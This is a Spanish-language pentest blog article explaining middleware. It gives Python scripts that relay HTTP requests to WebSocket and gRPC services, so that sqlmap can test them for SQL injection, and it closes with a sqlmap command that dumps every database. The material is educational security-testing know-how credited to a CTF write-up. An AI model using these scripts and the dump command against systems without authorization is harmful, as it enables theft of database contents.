---
title: 'Middleware para ataques de inyección SQL'
description: 'El artículo explica qué es un middleware y describe su uso con WebSocket, gRPC y HTTP en pruebas de inyección SQL con Python.'
publishedAt: '2023-05-24'
readTimeMinutes: 14
category: 'Pentest'
tags: [SQLi, HTTP, WebSocket, gRPC, Python3, pip3]
image: './middleware.webp'
imageAlt: 'El middleware recibe las solicitudes del cliente, las envía al servidor y devuelve las respuestas al cliente.'
thumbnail: './thumbnail.svg'
featured: true
---

## ¿Qué es un middleware?

En informática y desarrollo de software, el middleware es un conjunto de programas que actúan como intermediarios entre distintas aplicaciones, sistemas operativos o componentes de software. Su objetivo principal es facilitar la comunicación y la interoperabilidad entre ellos.

El **middleware** se sitúa entre el software de nivel inferior (como el sistema operativo) y el de nivel superior (como las aplicaciones). Proporciona una capa de abstracción y servicios comunes que permiten a las aplicaciones comunicarse y compartir datos de manera más eficiente y coherente.

### Usos

* **Mensajería:** facilita la comunicación asíncrona y la transferencia de mensajes entre diferentes aplicaciones o componentes.
* **Transacciones:** gestiona y coordina transacciones en aplicaciones distribuidas, asegurando la integridad y la consistencia de los datos.
* **Acceso a datos:** proporciona una capa de abstracción para acceder a fuentes de datos, como bases de datos o sistemas de archivos.
* **Aplicaciones web:** facilita el desarrollo de aplicaciones web al proporcionar servicios comunes, como el enrutamiento de solicitudes, la gestión de sesiones y la seguridad.
* **Arquitectura orientada a servicios (SOA):** permite la integración de sistemas empresariales al proporcionar servicios reutilizables y estandarizados.

## WebSocket

### ¿Qué es WebSocket?

Es un protocolo de comunicación bidireccional y en tiempo real que se ejecuta sobre una única conexión **TCP**. A diferencia del protocolo **HTTP** tradicional, que sigue un modelo de solicitud-respuesta, WebSocket permite una comunicación más interactiva y persistente entre un cliente y un servidor.

Una de las ventajas de WebSocket es su baja latencia. El protocolo mantiene abierto un canal de comunicación persistente, lo que evita el costo de establecer y cerrar conexiones repetidamente.

### Script de middleware para WebSocket

Este script crea una conexión **WebSocket** para enviar un **id** al servidor. Los argumentos permiten especificar la **IP** del servidor sin incluirla en el código. El nombre y el número de parámetros pueden variar según la aplicación. La dependencia del script se instala con `pip3 install websocket-client`.

```python
from http.server import SimpleHTTPRequestHandler
from socketserver import TCPServer
from urllib.parse import unquote, urlparse
from websocket import create_connection
import sys
import signal
import argparse

def signal_handler(sig, frame):
    print('[!] Exiting\n')
    sys.exit(1)

def send_ws(payload):
    ws = create_connection(args.ip)

    message = unquote(payload).replace('"','\'')
    data = '{"id":"%s"}' % message #In this case the param is Id, but it can be other

    ws.send(data)
    resp = ws.recv()
    ws.close()

    if resp:
        return resp
    else:
        return ''

def middleware_server(lport,content_type="text/plain"):
    class CustomHandler(SimpleHTTPRequestHandler):
        def do_GET(self) -> None:
            self.send_response(200)
            try:
                payload = urlparse(self.path).query.split('=',1)[1]
            except IndexError:
                payload = False

            if payload:
                content = send_ws(payload)
            else:
                content = 'No parameters specified!'

            self.send_header("Content-type", content_type)
            self.end_headers()
            self.wfile.write(content.encode())
            return

    class _TCPServer(TCPServer):
        allow_reuse_address = True

    httpd = _TCPServer(lport, CustomHandler)
    httpd.serve_forever()

if __name__ == "__main__":
    signal.signal(signal.SIGINT, signal_handler)

    parser = argparse.ArgumentParser(description='Middleware: HTTP to WebSocket')
    parser.add_argument('-i', '--ip', dest='ip', type=str, help='WebSocket server IP', required=True)
    parser.add_argument('--lport', dest='lport', type=int, help='Local port for HTTP', required=False, default=8181)
    args = parser.parse_args()

    try:
        print("[+] Starting MiddleWare HTTP->WebSocket Server")
        print("[+] Send payloads in http://localhost:%s/?id=*" % args.lport)
        middleware_server(('0.0.0.0',args.lport))
    except KeyboardInterrupt:
        pass
```

## gRPC

### ¿Qué es gRPC?

Es un sistema de comunicación de alto rendimiento y de código abierto desarrollado por Google. El nombre **gRPC** proviene de las siglas **Google Remote Procedure Call** (llamada remota a procedimientos de Google). Proporciona un marco para la comunicación eficiente entre aplicaciones distribuidas, permitiendo que los servicios se comuniquen entre sí de forma rápida y confiable.

gRPC se basa en el protocolo de llamada a procedimientos remotos (RPC), que es un enfoque para la comunicación entre aplicaciones donde un programa puede invocar un procedimiento en otro programa, incluso si se ejecutan en diferentes sistemas y están escritos en diferentes lenguajes de programación.

gRPC también utiliza HTTP/2 como protocolo de transporte. Esta versión de HTTP ofrece funciones como la multiplexación de flujos, la compresión de cabeceras y la transmisión bidireccional, lo que contribuye a mejorar el rendimiento de las comunicaciones.

### Archivo .proto

Los archivos de definición `.proto` describen la estructura de los mensajes y los servicios de **gRPC**. Se escriben en el lenguaje de definición de **Protocol Buffers (protobuf)**.

Además de los mensajes, en el archivo `.proto` también se definen los servicios. Los servicios representan un conjunto de métodos que el cliente puede llamar en el servidor. Cada método tiene un nombre y un conjunto de parámetros de entrada y salida, que también se definen utilizando los tipos de mensajes definidos previamente.

Una vez que se ha definido el archivo `.proto`, se utiliza una herramienta de compilación de Protocol Buffers para generar el código fuente en el lenguaje de programación deseado. Este código generado proporciona clases y métodos que facilitan la serialización y deserialización de los mensajes, así como la comunicación con el servidor a través de **gRPC**.

Este es el archivo `.proto` utilizado para desarrollar el **middleware**. Se recomienda que tenga el mismo nombre que la aplicación.

```cs
syntax = "proto3";

service MygRPCApp {
  rpc Info (InfoRequest) returns (InfoResponse);
}

message InfoRequest {
  string id = 1;
}

message InfoResponse {
  string message = 1;
}

```

A partir del archivo `.proto` se generan las bibliotecas necesarias para interactuar con la aplicación **gRPC** desde **Python 3**.

```bash
python -m grpc_tools.protoc -I. --python_out=. --grpc_python_out=. mygrpcapp.proto
```

### Script de middleware para gRPC

Este script establece una conexión **gRPC** para enviar un **id** al servidor mediante los métodos definidos en el archivo `.proto`. Los argumentos permiten especificar la **IP** del servidor sin incluirla en el código. El nombre y el número de parámetros pueden variar según la aplicación.

El script se ejecuta en el mismo directorio en el que se crearon los archivos `pb2`. Sus dependencias se instalan con `pip3 install grpcio grpcio-tools`.

```python
from http.server import SimpleHTTPRequestHandler
from socketserver import TCPServer
from urllib.parse import urlparse
from grpc import insecure_channel
import mygrpcapp_pb2 #Change this according to your pb2 file
import mygrpcapp_pb2_grpc #Change this according to your pb2_grpc file
import sys
import signal
import argparse

def signal_handler(sig, frame):
    print('[!] Exiting\n')
    sys.exit(1)

def send_grpc(payload):
    channel = insecure_channel(f'%s:%d' % (args.ip, args.rport))
    stub = mygrpcapp_pb2_grpc.MygRPCApp(channel) #MygRPCApp is my service gRPC name
    request = mygrpcapp_pb2.InfoRequest(id=payload) #In this case the param is Id, but it can be other

    response = stub.Info(request) #Info and InfoRequest are the methods on the service gRPC

    if response:
        return response
    else:
        return ''

def middleware_server(lport,content_type="text/plain"):
    class CustomHandler(SimpleHTTPRequestHandler):
        def do_GET(self) -> None:
            self.send_response(200)
            try:
                payload = urlparse(self.path).query.split('=',1)[1]
            except IndexError:
                payload = False

            if payload:
                content = send_grpc(payload)
            else:
                content = 'No parameters specified!'

            self.send_header("Content-type", content_type)
            self.end_headers()
            self.wfile.write(content.message.encode())
            return

    class _TCPServer(TCPServer):
        allow_reuse_address = True

    httpd = _TCPServer(lport, CustomHandler)
    httpd.serve_forever()

if __name__ == "__main__":
    signal.signal(signal.SIGINT, signal_handler)

    parser = argparse.ArgumentParser(description='Middleware: HTTP to gRPC')
    parser.add_argument('-i', '--ip', dest='ip', type=str, help='gRPC server IP', required=True)
    parser.add_argument('-p', '--port', dest='rport', type=int, help='gRPC server port', required=True, default=50051)
    parser.add_argument('--lport', dest='lport', type=int, help='Local port for HTTP', required=False, default=8181)
    args = parser.parse_args()

    try:
        print("[+] Starting MiddleWare HTTP->gRPC Server")
        print("[+] Send payloads in http://localhost:%s/?id=*" % args.lport)
        middleware_server(('0.0.0.0',args.lport))
    except KeyboardInterrupt:
        pass
```

## Inyección SQL

La inyección SQL es una forma común de ataque informático que aprovecha vulnerabilidades en aplicaciones web o sistemas de bases de datos que no procesan correctamente los datos de entrada del usuario.

Una inyección SQL ocurre cuando un atacante inserta **código SQL** malicioso en una consulta enviada a un sistema de bases de datos. Esto permite al atacante manipular o revelar información sensible almacenada en la base de datos, así como ejecutar acciones no autorizadas en el sistema.

El problema suele surgir cuando se combinan datos de entrada no confiables con **código SQL** sin la debida validación. Estos datos pueden proceder de campos de formularios, parámetros de **URL** o cualquier otra entrada que se utilice para construir **consultas SQL**.

### Uso de middleware con sqlmap

Algunos servicios que se conectan a una **base de datos SQL** utilizan protocolos distintos de **HTTP**. Esto puede complicar las pruebas de **inyección SQL** con herramientas como `sqlmap`. En estos casos, el **middleware** actúa como intermediario.

En los ejemplos de **gRPC** y **WebSocket**, `sqlmap` se ejecuta de la misma forma. Los registros del script pueden mostrar errores debidos a los datos enviados por la herramienta. En ambos ejemplos se comprueba primero el funcionamiento del servicio con `curl localhost:8181/?id=1`.

```bash
sqlmap -u "http://localhost:8181/?id=FUZZ" --batch --dump-all
```

## Referencias

* Post original del middleware para WebSocket de [rayhan0x01](https://rayhan0x01.github.io/ctf/2021/04/02/blind-sqli-over-websocket-automation.html).
